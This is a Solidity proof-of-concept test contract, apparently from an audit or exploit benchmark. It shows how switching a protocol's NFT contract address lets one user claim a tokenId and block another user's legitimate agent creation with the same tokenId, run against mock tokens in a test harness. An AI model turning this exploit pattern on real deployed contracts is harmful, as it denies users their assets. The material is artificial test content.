// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L00_r1 is ExhibitHarness {
    MockERC721 oldNFT;
    MockERC721 newNFT;
    address alice = address(0xA11CE1);
    address bob = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        oldNFT = new MockERC721();
        newNFT = new MockERC721();
        oldNFT.mint(alice, 4);
        newNFT.mint(bob, 4);
        newNFT.mint(bob, 5);

        _victim(bob);
        _attacker(alice);

        // Point protocol at the new NFT contract; Bob's first legitimate creation with tokenId 5
        blueprint.setNFTContractAddress(address(newNFT));
        bytes memory data1 = abi.encodeWithSelector(
            BlueprintCore.createAgentWithNFT.selector,
            bytes32(uint256(1)), "proposal1", address(0), "url1", uint256(5)
        );
        vm.prank(bob);
        bool okBefore = _probe("bobCreateAgentWithNFT", address(blueprint), data1);
        assertTrue(okBefore, "probe1 should succeed");

        // Switch to old NFT contract; Alice consumes tokenId 4, poisoning nftTokenIdMap[4]
        blueprint.setNFTContractAddress(address(oldNFT));
        vm.prank(alice);
        blueprint.createAgentWithNFT(bytes32(uint256(2)), "proposal2", address(0), "url2", 4);

        // Switch back to new NFT contract; Bob's fresh tokenId 4 should now be blocked
        blueprint.setNFTContractAddress(address(newNFT));
        bytes memory data2 = abi.encodeWithSelector(
            BlueprintCore.createAgentWithNFT.selector,
            bytes32(uint256(3)), "proposal3", address(0), "url3", uint256(4)
        );
        vm.prank(bob);
        bool okAfter = _probe("bobCreateAgentWithNFT", address(blueprint), data2);
        assertFalse(okAfter, "probe2 should revert due to tokenId collision");
    }
}
